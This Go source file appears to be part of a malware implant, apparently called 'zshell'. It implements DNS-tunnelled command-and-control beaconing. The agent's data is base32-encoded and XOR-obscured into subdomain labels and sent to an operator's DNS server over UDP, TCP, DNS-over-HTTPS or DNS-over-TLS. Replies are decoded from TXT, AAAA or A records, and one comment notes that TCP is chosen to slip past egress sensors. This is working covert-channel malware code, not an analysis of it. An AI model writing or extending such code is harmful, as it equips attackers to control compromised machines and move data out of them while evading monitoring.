//go:build linux || windows || darwin
// +build linux windows darwin

package main

import (
	"bytes"
	"context"
	"encoding/base32"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"net/http"
	"strings"
	"time"
)

// sendDNSBeacon performs a DNS TXT-based C2 beacon.
// It builds one or more queries with the agent UUID, fragment metadata and
// base32-encoded JSON request fragments in the subdomain, sends them to the C2
// DNS server, and reads the response. Requests larger than one DNS qname can
// carry are split into fragments, each below the 253-character qname limit.
// Supports UDP, DNS-over-TCP (RFC 1035), DNS-over-HTTPS (DoH), and
// DNS-over-TLS (DoT) based on config. The response record type (TXT, AAAA or A)
// is selected by the DNSIPv6 / DNSARecordTunnel flags; the server picks the
// matching tunnel automatically from the query type.
func sendDNSBeacon(body []byte) []byte {
	domain := DNSDomain
	if domain == "" {
		return nil
	}
	dnsServer := DNSServer
	if dnsServer == "" {
		return nil
	}

	// Build the query names: <hex-uuid>[.<total_index>.<base32data>...].dns.<domain>
	uuidHex := hexEncodedUUID(agentUUID)
	queries := buildDNSQueryNames(uuidHex, body)

	// Determine DNS transport: DoH > DoT > TCP > UDP
	dohURL := DNSDoHURL
	dotAddr := DNSDoTAddr

	var lastResp []byte
	for i, qname := range queries {
		var resp []byte
		switch {
		case dohURL != "":
			resp = sendDNSDoH(dohURL, qname)
		case dotAddr != "":
			resp = sendDNSDoT(dotAddr, qname)
		case DNSTCP:
			resp = sendDNSTCP(dnsServer, qname)
		default:
			resp = sendDNSUDP(dnsServer, qname)
		}
		if i == len(queries)-1 {
			// Only the final fragment carries the full response; intermediate
			// queries are acknowledged with a blank record which parses to nil.
			lastResp = resp
		}
	}

	// Reverse the response-side XOR obscuring (keyed by the agent UUID, which
	// the server derives from the same qname label) so the encrypted envelope
	// is recovered unchanged.
	if DNSObscure && len(lastResp) > 0 {
		lastResp = xorBytes(lastResp, dnsObfuscateKey(uuidHex))
	}
	return lastResp
}

// dnsObfuscateKey derives the deterministic XOR key used to obscure DNS
// fragments and responses. It is keyed by the agent UUID so the server — which
// learns the UUID from the unobscured qname label — can apply the identical
// transform without a pre-shared side channel.
func dnsObfuscateKey(agentID string) []byte {
	if agentID == "" {
		return []byte("zshell")
	}
	return []byte(agentID)
}

// xorBytes applies a repeating-key XOR. It is its own inverse.
func xorBytes(data, key []byte) []byte {
	if len(key) == 0 {
		return data
	}
	out := make([]byte, len(data))
	for i, b := range data {
		out[i] = b ^ key[i%len(key)]
	}
	return out
}

// dnsQueryType returns the request/response record type for this agent's DNS
// profile: A-record tunneling (1) when DNSARecordTunnel is set, AAAA (28) when
// DNSIPv6 is set, otherwise TXT (16).
func dnsQueryType() uint16 {
	switch {
	case DNSARecordTunnel:
		return 1
	case DNSIPv6:
		return 28
	default:
		return 16
	}
}

// dnsFragmentMaxBody is the maximum plaintext bytes per DNS fragment. 57 bytes
// encode to ≤ 92 base32 characters, which fits in two 63-char DNS labels and
// keeps the assembled qname well below the 253-character limit for any
// realistic domain.
const dnsFragmentMaxBody = 57

// buildDNSQueryNames splits body into base32 fragments and returns one DNS
// query name per fragment. Each name is guaranteed to stay under the DNS
// 253-character qname cap so recursive resolvers accept it.
func buildDNSQueryNames(uuidHex string, body []byte) []string {
	if len(body) == 0 {
		return []string{uuidHex + ".dns." + DNSDomain}
	}
	total := (len(body) + dnsFragmentMaxBody - 1) / dnsFragmentMaxBody
	names := make([]string, 0, total)
	for i := 0; i < total; i++ {
		start := i * dnsFragmentMaxBody
		end := start + dnsFragmentMaxBody
		if end > len(body) {
			end = len(body)
		}
		frag := body[start:end]
		if DNSObscure {
			frag = xorBytes(frag, dnsObfuscateKey(uuidHex))
		}
		encoded := base32.StdEncoding.EncodeToString(frag)
		encoded = strings.TrimRight(encoded, "=")
		meta := fmt.Sprintf("%d_%d", total, i)
		labels := []string{uuidHex, meta}
		for j := 0; j < len(encoded); j += 63 {
			e := j + 63
			if e > len(encoded) {
				e = len(encoded)
			}
			labels = append(labels, encoded[j:e])
		}
		names = append(names, strings.Join(labels, ".")+".dns."+DNSDomain)
	}
	return names
}

// dnsDialAddress normalizes an operator-supplied DNS server into a dialable
// host:port. The old code appended ":53" unconditionally, so a perfectly valid
// "127.0.0.1:5353" (common for local resolvers and test harnesses) became
// "127.0.0.1:5353:53" and every DNS beacon failed to dial. Bare IPv6 literals
// are bracketed by JoinHostPort.
func dnsDialAddress(server string) string {
	s := strings.TrimSpace(server)
	if s == "" {
		return ""
	}
	if _, _, err := net.SplitHostPort(s); err == nil {
		return s
	}
	return net.JoinHostPort(s, "53")
}

// sendDNSUDP sends a DNS query via plain UDP.
func sendDNSUDP(dnsServer, qname string) []byte {
	qtype := dnsQueryType()
	pkt := buildDNSQuery(qname, qtype)

	conn, err := net.DialTimeout("udp", dnsDialAddress(dnsServer), 5*time.Second)
	if err != nil {
		if Debug {
			fmt.Printf("[!] DNS UDP dial failed: %v\n", err)
		}
		return nil
	}
	defer conn.Close()

	conn.SetDeadline(time.Now().Add(10 * time.Second))
	if _, err := conn.Write(pkt); err != nil {
		return nil
	}

	resp := make([]byte, 4096)
	n, err := conn.Read(resp)
	if err != nil {
		return nil
	}

	return parseDNSResponse(resp[:n], qtype, binary.BigEndian.Uint16(pkt[0:2]), qname)
}

// sendDNSDoH sends a DNS query via DNS-over-HTTPS (RFC 8484).
func sendDNSDoH(dohURL, qname string) []byte {
	qtype := dnsQueryType()
	pkt := buildDNSQuery(qname, qtype)

	req, err := http.NewRequest("POST", dohURL, bytes.NewReader(pkt))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/dns-message")
	req.Header.Set("Accept", "application/dns-message")

	resp, err := client.Do(req)
	if err != nil {
		if Debug {
			fmt.Printf("[!] DNS DoH request failed: %v\n", err)
		}
		return nil
	}
	defer resp.Body.Close()

	if resp.StatusCode != 200 {
		return nil
	}

	// A DoH response body is a single DNS message, which the protocol caps at
	// 65535 bytes; anything larger is not a DNS answer. Reading beyond the
	// cap would only accept a hostile response (the DNS-over-TLS and TCP
	// paths enforce the same 16-bit length field).
	body, err := io.ReadAll(io.LimitReader(resp.Body, 65535))
	if err != nil {
		return nil
	}

	return parseDNSResponse(body, qtype, binary.BigEndian.Uint16(pkt[0:2]), qname)
}

// sendDNSDoT sends a DNS query via DNS-over-TLS (RFC 7858).
func sendDNSDoT(dotAddr, qname string) []byte {
	qtype := dnsQueryType()
	pkt := buildDNSQuery(qname, qtype)

	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	conn, err := utlsDialContext(ctx, "tcp", dotAddr)
	if err != nil {
		if Debug {
			fmt.Printf("[!] DNS DoT dial failed: %v\n", err)
		}
		return nil
	}
	defer conn.Close()

	conn.SetDeadline(time.Now().Add(10 * time.Second))
	// DNS over TCP: 2-byte length prefix
	tcpPkt := make([]byte, 2+len(pkt))
	binary.BigEndian.PutUint16(tcpPkt[:2], uint16(len(pkt)))
	copy(tcpPkt[2:], pkt)

	if _, err := conn.Write(tcpPkt); err != nil {
		return nil
	}

	// Read response: 2-byte length prefix + response
	var respLen uint16
	if err := binary.Read(conn, binary.BigEndian, &respLen); err != nil {
		return nil
	}
	if respLen == 0 || respLen > 4096 {
		return nil
	}
	respBody := make([]byte, respLen)
	if _, err := io.ReadFull(conn, respBody); err != nil {
		return nil
	}

	return parseDNSResponse(respBody, qtype, binary.BigEndian.Uint16(pkt[0:2]), qname)
}

// sendDNSTCP sends a DNS query over a plain TCP connection (RFC 1035
// length-prefix framing). Some egress sensors only inspect UDP DNS, so TCP can
// slip past them; it is also required when a single query/response exceeds the
// 512-byte UDP datagram limit.
func sendDNSTCP(dnsServer, qname string) []byte {
	qtype := dnsQueryType()
	pkt := buildDNSQuery(qname, qtype)

	conn, err := net.DialTimeout("tcp", dnsDialAddress(dnsServer), 5*time.Second)
	if err != nil {
		if Debug {
			fmt.Printf("[!] DNS TCP dial failed: %v\n", err)
		}
		return nil
	}
	defer conn.Close()

	conn.SetDeadline(time.Now().Add(10 * time.Second))
	tcpPkt := make([]byte, 2+len(pkt))
	binary.BigEndian.PutUint16(tcpPkt[:2], uint16(len(pkt)))
	copy(tcpPkt[2:], pkt)

	if _, err := conn.Write(tcpPkt); err != nil {
		return nil
	}

	var respLen uint16
	if err := binary.Read(conn, binary.BigEndian, &respLen); err != nil {
		return nil
	}
	// respLen is a uint16 wire field; the > MaxUint16 half of the old
	// comparison was statically unreachable, keep only the zero check.
	if respLen == 0 {
		return nil
	}
	respBody := make([]byte, respLen)
	if _, err := io.ReadFull(conn, respBody); err != nil {
		return nil
	}

	return parseDNSResponse(respBody, qtype, binary.BigEndian.Uint16(pkt[0:2]), qname)
}

// hexEncodedUUID converts UUID with dashes to a hex-only string
func hexEncodedUUID(uuid string) string {
	return strings.ReplaceAll(uuid, "-", "")
}

// buildDNSQuery builds a raw DNS query packet for the given domain name and qtype.
func buildDNSQuery(name string, qtype uint16) []byte {
	encoded := encodeDNSName(name)

	// Header (12 bytes)
	hdr := make([]byte, 12)
	// ID (random)
	binary.BigEndian.PutUint16(hdr[0:2], uint16(rng.Uint32()))
	// Flags: standard query, recursion desired
	binary.BigEndian.PutUint16(hdr[2:4], 0x0100)
	// QDCOUNT = 1
	binary.BigEndian.PutUint16(hdr[4:6], 1)
	// ANCOUNT = 0
	binary.BigEndian.PutUint16(hdr[6:8], 0)
	// NSCOUNT = 0
	binary.BigEndian.PutUint16(hdr[8:10], 0)
	// ARCOUNT = 0
	binary.BigEndian.PutUint16(hdr[10:12], 0)

	// Question
	q := encoded
	// QTYPE
	q = append(q, byte(qtype>>8), byte(qtype))
	// QCLASS: IN = 1
	q = append(q, 0, 1)

	return append(hdr, q...)
}

// encodeDNSName encodes a domain name in DNS label format.
func encodeDNSName(name string) []byte {
	var buf []byte
	labels := strings.Split(name, ".")
	for _, label := range labels {
		if len(label) == 0 {
			continue
		}
		buf = append(buf, byte(len(label)))
		buf = append(buf, []byte(label)...)
	}
	buf = append(buf, 0) // root label
	return buf
}

// readDNSName decodes the (uncompressed) name at offset and returns it without
// a trailing dot, or "" when the encoding is malformed.
func readDNSName(pkt []byte, offset int) string {
	var sb strings.Builder
	hops := 0
	for offset < len(pkt) {
		c := pkt[offset]
		if c == 0 {
			return sb.String()
		}
		if c&0xC0 == 0xC0 {
			// Compression pointers are legal in questions; follow one hop.
			if offset+1 >= len(pkt) {
				return ""
			}
			ptr := int(binary.BigEndian.Uint16(pkt[offset:offset+2]) & 0x3FFF)
			hops++
			if ptr >= len(pkt) || hops > 4 {
				return ""
			}
			offset = ptr
			continue
		}
		if int(c) > 63 || offset+1+int(c) > len(pkt) {
			return ""
		}
		sb.Write(pkt[offset+1 : offset+1+int(c)])
		sb.WriteByte('.')
		offset += 1 + int(c)
	}
	return ""
}

// parseDNSResponse parses a DNS response packet for TXT (16) or AAAA (28)
// records. txid and qname come from the query that was just sent: a hostile or
// stale resolver/cache must not be able to feed the agent a response for a
// different question. The tunnel payload itself stays AEAD-authenticated, so
// this is about refusing misdirected/spoofed answers, not about trusting the
// record contents.
func parseDNSResponse(pkt []byte, qtype, txid uint16, qname string) []byte {
	if len(pkt) < 12 {
		return nil
	}
	// QR=0 means this is a query, not a response.
	if pkt[2]&0x80 == 0 {
		return nil
	}
	// Only NOERROR carries tunnel data; NXDOMAIN/SERVFAIL/etc. are failures.
	if rcode := pkt[3] & 0x0F; rcode != 0 {
		return nil
	}
	// Transaction ID must match the outstanding query (0 disables the check
	// for callers that do not track it).
	if txid != 0 && binary.BigEndian.Uint16(pkt[0:2]) != txid {
		return nil
	}

	ancount := binary.BigEndian.Uint16(pkt[6:8])
	offset := 12

	// Skip question section, validating it against what we asked.
	qStart := offset
	for offset < len(pkt) {
		if pkt[offset] == 0 {
			offset++
			break
		}
		if pkt[offset]&0xC0 == 0xC0 {
			offset += 2
			break
		}
		offset += int(pkt[offset]) + 1
	}
	if offset+4 > len(pkt) {
		return nil
	}
	if qname != "" {
		asked := readDNSName(pkt, qStart)
		if asked == "" || !strings.EqualFold(strings.TrimSuffix(asked, "."), strings.TrimSuffix(qname, ".")) {
			return nil
		}
	}
	if gotQType := binary.BigEndian.Uint16(pkt[offset : offset+2]); gotQType != qtype {
		return nil
	}
	offset += 4 // skip QTYPE + QCLASS

	if offset > len(pkt) {
		return nil
	}

	var txts []string
	for i := 0; i < int(ancount) && offset < len(pkt); i++ {
		if offset+2 > len(pkt) {
			break
		}
		if pkt[offset]&0xC0 == 0xC0 {
			offset += 2
		} else {
			for offset < len(pkt) && pkt[offset] != 0 {
				offset += int(pkt[offset]) + 1
			}
			offset++
		}

		if offset+10 > len(pkt) {
			break
		}
		rtype := binary.BigEndian.Uint16(pkt[offset : offset+2])
		offset += 2
		offset += 2 // CLASS
		offset += 4 // TTL
		rdlength := binary.BigEndian.Uint16(pkt[offset : offset+2])
		offset += 2

		if rtype == 16 { // TXT
			end := offset + int(rdlength)
			if end > len(pkt) {
				end = len(pkt)
			}
			pos := offset
			for pos < end {
				if pos >= len(pkt) {
					break
				}
				txtLen := int(pkt[pos])
				pos++
				if pos+txtLen > len(pkt) {
					break
				}
				txts = append(txts, string(pkt[pos:pos+txtLen]))
				pos += txtLen
			}
		} else if rtype == 28 { // AAAA (IPv6)
			// AAAA tunneling packs the base64 payload into 16-byte rdata
			// chunks (ASCII text), not a real IPv6 address. Append the raw
			// bytes as a base64 chunk so the concatenated string decodes.
			if rdlength > 0 && offset+int(rdlength) <= len(pkt) {
				txts = append(txts, string(pkt[offset:offset+int(rdlength)]))
			}
		} else if rtype == 1 { // A — A-record tunneling packs the base64 payload into 4-byte rdata chunks.
			if rdlength == 4 && offset+4 <= len(pkt) {
				txts = append(txts, string(pkt[offset:offset+4]))
			}
		}
		offset += int(rdlength)
	}

	if len(txts) == 0 {
		return nil
	}

	combined := strings.Join(txts, "")
	combined = strings.TrimSpace(combined)
	if combined == "" || combined == " " {
		return nil
	}

	data, err := base64.StdEncoding.DecodeString(combined)
	if err != nil {
		if Debug {
			fmt.Printf("[!] DNS base64 decode failed: %v\n", err)
		}
		return nil
	}
	return data
}
